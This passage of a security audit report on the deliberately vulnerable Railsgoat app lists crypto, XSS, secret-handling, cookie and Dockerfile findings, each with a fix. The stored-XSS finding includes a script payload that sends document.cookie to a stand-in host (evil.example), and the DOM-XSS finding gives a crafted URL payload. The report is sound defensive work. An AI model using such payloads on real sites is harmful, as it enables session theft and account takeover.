```
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: AES-256-CBC is used with no HMAC/AEAD tag. An attacker who can write to the `encrypted_ssn` column (e.g. via mass assignment, SQL injection, or a compromised admin path) can flip bits in the ciphertext to control the decrypted plaintext (classic CBC bit-flipping), and `aes.final` will raise a padding error only sometimes, giving an oracle. Use AES-256-GCM (or encrypt-then-MAC) to provide integrity and confidentiality.

### [LOW] Key truncated to 32 bytes without a KDF
- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-326
- **Evidence**:
```
    aes.key = key[0..31]
```
- **Explanation**: The key material is used raw and truncated to 32 bytes rather than being passed through a KDF (HKDF/PBKDF2). If `KEY` is a passphrase or short string, entropy is low and the effective key strength is far below AES-256; truncation also silently discards any additional key material.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied profile data (set at signup/account settings). Calling `.html_safe` disables Rails' automatic HTML escaping, so any markup a user stores in their first name is rendered verbatim into the page. A payload such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` or `<img src=x onerror=...>` is executed in the browser of every visitor who views the header — including administrators — enabling session/cookie theft, CSRF-token exfiltration, and account takeover. The comment in the code shows the escaping was deliberately removed on a false assumption that `html_safe` is safe. Fix: render `<%= current_user.first_name %>` (auto-escaped) and only use `html_safe` on vetted, sanitized content (e.g. `sanitize`).

## app/views/sessions/new.html.erb

### [HIGH] Reflected DOM XSS via URL hash written with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value taken from `location.hash` is decoded and concatenated directly into an HTML string passed to `document.write`, with no escaping or sanitization. An attacker can craft a URL such as `https://host/login#x=<img src=x onerror=alert(document.cookie)>` (or `#a=<script>...</script>`) and send it to a victim. Because the payload executes in the context of the application's origin on the unauthenticated login page, the attacker can steal session cookies/CSRF tokens, phish credentials by rendering a fake login form, or redirect the user to a malicious site. The `try/catch` only suppresses errors and provides no protection. The fix is to use `textContent` (or `innerText`) on a created element instead of `document.write` with interpolated HTML.

## config/initializers/constants.rb

### [HIGH] Hardcoded secret (access token salt) committed to source control
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/verify access tokens is a hardcoded literal in a tracked source file. Anyone with read access to the repository (including forks, CI logs, backups, or leaked archives) obtains the salt, so token values can be forged offline by recomputing the digest/HMAC for arbitrary user IDs or roles, leading to authentication bypass and full account takeover. Secrets of this kind must be supplied via environment variables/credentials manager (e.g. `Rails.application.credentials` or `ENV.fetch("ACCESS_TOKEN_SALT")`) and rotated.

### [MEDIUM] Hardcoded static initialization vector for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```ruby
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed, hardcoded IV reused for every encryption operation destroys the semantic security of the cipher: identical plaintexts always produce identical ciphertexts, enabling known-plaintext/ciphertext-pattern analysis and detection of repeated data, and (for CBC-like modes) enabling plaintext recovery via the first-block relationship. The IV must be randomly generated per encryption and stored alongside the ciphertext.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key committed to source control
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The secret key used by the application (e.g., for `MessageEncryptor`, `ActiveSupport::MessageVerifier`, signed cookies, or `has_secure_token` style operations) is a fixed literal stored in version control. Anyone with repository read access — including forks, CI logs, backups, or leaked archives — obtains the key and can forge signed/encrypted values, tamper with session or cookie data, or decrypt protected data. The value is also trivially guessable (sequential digit pattern), so even without source access it offers no entropy. Additionally, the `Rails.env.production?` branch is empty, so no key is loaded from a secure source (ENV/credentials) in production, meaning deployments either crash or fall back to insecure defaults. Remediation: load the key from `ENV` or Rails encrypted credentials, fail fast if unset, and rotate the exposed value.

## config/initializers/session_store.rb

### [LOW] Session cookie missing HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: Explicitly disabling the `HttpOnly` attribute on the session cookie means the raw session cookie value is readable by JavaScript via `document.cookie`. If any reflected or stored XSS flaw exists elsewhere in the application (Railsgoat is deliberately vulnerable), an attacker's injected script can exfiltrate `_railsgoat_session` and replay it to impersonate the victim, hijacking the authenticated session. The `httponly: false` setting also weakens defense-in-depth for cookie theft via XSS generally. It should be `httponly: true` (the Rails default), ideally combined with `secure: true` and `same_site: :lax` in production.

## openshift-configs/Dockerfile

### [HIGH] Container image runs as root (no non-root USER)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never issues a `USER` directive, so the container process (the Rails app) starts as UID 0. The `chgrp -R 0` / `g+rwX` pattern is the OpenShift arbitrary-UID convention, but it does not drop root privileges — the entrypoint still runs as root. Any code-execution flaw in the application (RCE via deserialization, template injection, gem vulnerability) yields full root inside the container, allowing tampering with the image filesystem, credential files, and lateral movement to the pod's service account token mounted at `/var/run/secrets/kubernetes.io/serviceaccount`. Fix: add `USER 1001` (or `USER nonroot`) after the permission setup and ensure the app only needs group-0 read/write.

### [MEDIUM] End-of-life base image with unpatched interpreter and OS vulnerabilities
- **File**: `openshift-configs/Dockerfile:1-2`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: Ruby 2.6.5 reached end of life in April 2022 and receives no security patches; the pinned Debian base (buster) is likewise EOL and unpatched. Numerous CVEs affect Ruby 2.6 (e.g. CVE-2020-25613/CVE-2020-25614 in WEBrick, CVE-2021-31810 in Psych, CVE-2022-31000/31001/31002 in the mail gem, CVE-2022-36073 in the `racc`/`date` parsing chain) and the bundled OpenSSL/libpq. Additionally `apt-get install` without `rm -rf /var/lib/apt/lists/*` leaves the package index in the image, and no `--no-install-recommends` is used, expanding the attack surface. An attacker who can reach the app can exploit an unpatched interpreter/library flaw. Fix: move to a supported Ruby (3.x) on a supported base image, pin by digest, and clean the apt lists.

### [LOW] `ADD .` copies the entire build context into the image
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies every file in the build context — including any `.env`, `config/master.key`, `config/credentials.yml.enc`, `.git` history, or local `Gemfile` overrides — into the final image layer, where they are readable by the (root) application process and recoverable from the image registry. `ADD` also auto-extracts local tarballs, which can overwrite arbitrary paths in the image. Fix: use `COPY` with an explicit allow-list of required paths and add a `.dockerignore` excluding secrets and VCS metadata.
